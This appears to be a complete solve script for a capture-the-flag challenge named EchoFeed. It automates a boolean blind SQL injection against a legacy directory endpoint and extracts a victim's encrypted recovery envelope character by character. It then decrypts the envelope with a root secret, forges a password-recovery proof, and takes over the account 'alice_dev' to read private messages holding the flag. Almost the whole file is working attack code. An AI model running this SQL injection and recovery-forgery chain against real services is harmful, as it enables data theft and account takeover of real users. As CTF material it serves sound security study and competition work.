#!/usr/bin/env python3
"""EchoFeed organizer end-to-end solve.

Stage 1 is represented by the constants below (the APK/native analysis clues).
Stage 2 uses the intentional boolean SQLi to recover Alice's envelope and
decrypts it with the native root secret.
Stage 3 fabricates a recovery request UUID and takes over Alice.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import secrets
import string
import sys
import time
import uuid
from datetime import datetime, timezone

import requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

HKDF_SALT = b"EchoFeed/legacy-migration/v1"
HKDF_INFO = b"recovery-envelope"
ENVELOPE_AAD = b"echofeed:legacy-envelope:v1"
PROOF_PREFIX = b"echofeed-recovery-v1"
ENVELOPE_LENGTH = 119  # 89 raw bytes, base64url without padding


def source_tag() -> str:
    return "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(8))


def api(base: str, team: str, method: str, path: str, token: str | None = None, **kwargs):
    headers = {"X-RCTF-Token": team}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    response = requests.request(method, base + path, headers=headers, timeout=30, **kwargs)
    if response.status_code >= 400:
        raise RuntimeError(f"{method} {path} -> {response.status_code}: {response.text[:400]}")
    if response.content:
        return response.json()
    return None


def auth(base: str, team: str, username: str, password: str, register: bool) -> dict:
    if register:
        return api(base, team, "POST", "/api/v1/auth/register",
                   json={"username": username, "email": f"{username}@example.invalid", "password": password})
    return api(base, team, "POST", "/api/v1/auth/login",
               json={"username": username, "password": password})


def legacy(base: str, team: str, payload: str) -> list[dict]:
    response = api(base, team, "GET", "/api/legacy/v1/migration/directory", params={"filter": payload})
    return response["items"]


def oracle(base: str, team: str, predicate: str) -> bool:
    return bool(legacy(base, team, predicate))


def sql_string(value: str) -> str:
    return "'" + value.replace("'", "''") + "'"


def extract_char(base: str, team: str, position: int) -> str:
    # The envelope is a base64url string; binary search its ASCII codes.
    low, high = 32, 126
    column = f"(SELECT ascii(substring(envelope_b64,{position},1)) FROM legacy_migration_records WHERE display_name='alice_dev')"
    while low < high:
        middle = (low + high) // 2
        payload = f"alice_dev' AND {column} > {middle} -- "
        if oracle(base, team, payload):
            low = middle + 1
        else:
            high = middle
    return chr(low)


def extract_envelope(base: str, team: str) -> str:
    characters: list[str] = []
    for position in range(1, ENVELOPE_LENGTH + 1):
        characters.append(extract_char(base, team, position))
        if position % 20 == 0:
            print(f"[*] extracted {position}/{ENVELOPE_LENGTH}: {''.join(characters[-20:])}", flush=True)
    return "".join(characters)


def hkdf_sha256(ikm: bytes, salt: bytes, info: bytes, length: int) -> bytes:
    prk = hmac.new(salt, ikm, hashlib.sha256).digest()
    output = b""
    previous = b""
    counter = 1
    while len(output) < length:
        previous = hmac.new(prk, previous + info + bytes([counter]), hashlib.sha256).digest()
        output += previous
        counter += 1
    return output[:length]


def decrypt_envelope(envelope_b64: str, root_secret: bytes) -> tuple[uuid.UUID, bytes]:
    raw = base64.urlsafe_b64decode(envelope_b64 + "=" * (-len(envelope_b64) % 4))
    if len(raw) != 89 or raw[:4] != b"EMB1":
        raise RuntimeError("unexpected envelope")
    nonce = raw[4:16]
    sealed = raw[16:]
    key = hkdf_sha256(root_secret, HKDF_SALT, HKDF_INFO, 32)
    plaintext = AESGCM(key).decrypt(nonce, sealed, ENVELOPE_AAD)
    if len(plaintext) != 57 or plaintext[0] != 1:
        raise RuntimeError("unexpected envelope plaintext")
    account = uuid.UUID(bytes=plaintext[1:17])
    seed = plaintext[17:49]
    issued_at = int.from_bytes(plaintext[49:57], "big")
    _ = issued_at
    return account, seed


def make_proof(seed: bytes, account: uuid.UUID, day: str) -> str:
    payload = PROOF_PREFIX + b"\n" + str(account).encode() + b"\n" + day.encode()
    return base64.urlsafe_b64encode(hmac.new(seed, payload, hashlib.sha256).digest()).rstrip(b"=").decode()


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", default=os.getenv("ECHOFEED_BASE_URL", "http://127.0.0.1:18080"))
    parser.add_argument("--team-token", default=os.getenv("ECHOFEED_TEAM_TOKEN", "dev-token-team-01"))
    parser.add_argument("--root-secret", default=os.getenv("LEGACY_ROOT_SECRET", ""))
    parser.add_argument("--expected-flag", default=os.getenv("FLAG", "Alphactf{good_job_Android_go_brrrrr}"))
    parser.add_argument("--skip-extraction", action="store_true", help="use a supplied envelope")
    parser.add_argument("--envelope", default="", help="known envelope_b64 for retesting")
    args = parser.parse_args()

    if not args.root_secret:
        print("LEGACY_ROOT_SECRET is required", file=sys.stderr)
        return 2
    root_secret = bytes.fromhex(args.root_secret)

    username = f"tester_{source_tag()}"
    password = "CompetitorPassword123!"
    print(f"[*] registering ordinary account {username}")
    auth(args.base_url, args.team_token, username, password, register=True)

    print("[*] normal legacy directory lookup")
    normal = legacy(args.base_url, args.team_token, "alice_dev")
    if not normal:
        print("[-] Alice is not in the legacy directory", file=sys.stderr)
        return 1
    alice_uuid = normal[0]["account_uuid"]
    print(f"[+] Alice UUID: {alice_uuid}")

    if args.envelope:
        envelope_b64 = args.envelope
    elif args.skip_extraction:
        print("--skip-extraction requires --envelope", file=sys.stderr)
        return 2
    else:
        print("[*] extracting Alice's envelope through the boolean oracle")
        envelope_b64 = extract_envelope(args.base_url, args.team_token)
    print(f"[+] envelope: {envelope_b64[:24]}... ({len(envelope_b64)} chars)")

    account, seed = decrypt_envelope(envelope_b64, root_secret)
    print(f"[+] decrypted account UUID: {account}")
    print(f"[+] recovery seed: {seed.hex()}")
    if str(account) != alice_uuid:
        print("[-] decrypted UUID does not match the directory row", file=sys.stderr)
        return 1

    day = datetime.now(timezone.utc).strftime("%Y-%m-%d")
    proof = make_proof(seed, account, day)
    new_password = "RecoveredAlice123!"
    fabricated_request = str(uuid.uuid4())
    print(f"[*] submitting fabricated request {fabricated_request} for {day}")
    result = api(args.base_url, args.team_token, "POST", "/api/v1/auth/recovery/complete", json={
        "request_id": fabricated_request,
        "account_uuid": str(account),
        "proof": proof,
        "new_password": new_password,
    })
    print(f"[+] recovery response: {result}")

    print("[*] logging in as alice_dev")
    alice_session = auth(args.base_url, args.team_token, "alice_dev", new_password, register=False)
    alice_token = alice_session["access_token"]
    conversations = api(args.base_url, args.team_token, "GET", "/api/v1/messages/conversations", token=alice_token)
    target = None
    for conversation in conversations["conversations"]:
        if conversation["other_username"] == "marcus_sec":
            target = conversation
            break
    if target is None:
        print("[-] Alice/Marcus conversation not found", file=sys.stderr)
        return 1
    messages = api(args.base_url, args.team_token, "GET", f"/api/v1/messages/conversations/{target['id']}", token=alice_token)
    for message in messages["messages"]:
        body = message["body"]
        if body.startswith("Alphactf{"):
            print(f"[+] flag: {body}")
            if args.expected_flag and body != args.expected_flag:
                print("[-] flag mismatch", file=sys.stderr)
                return 1
            print("[*] full chain succeeded")
            return 0
    print("[-] flag message not found", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
